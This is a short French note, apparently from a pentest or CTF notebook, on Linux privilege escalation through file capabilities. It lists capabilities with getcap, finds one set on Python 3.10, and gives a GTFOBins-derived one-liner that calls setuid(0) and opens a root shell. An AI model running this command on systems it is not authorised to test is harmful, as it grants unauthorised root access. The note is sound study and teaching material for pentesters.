---
icon: user-lock
---

# Capacités (Python3.10) - Élévation de privilèges Linux

Si nous filtrons par les capacités, Python 3.10 apparaît :

```bash
getcap -r / 2>/dev/null
```

Nous utilisons le site web [gtfobins](https://gtfobins.github.io/#+capabilities) pour obtenir de l'aide.

<figure><img src="../../../.gitbook/assets/Pasted image 20231127221330.png" alt=""><figcaption></figcaption></figure>

<pre class="language-bash"><code class="lang-bash"><strong>python3.10 -c 'import os; os.setuid(0); os.system("/bin/sh")'
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/Pasted image 20231126000503.png" alt=""><figcaption></figcaption></figure>
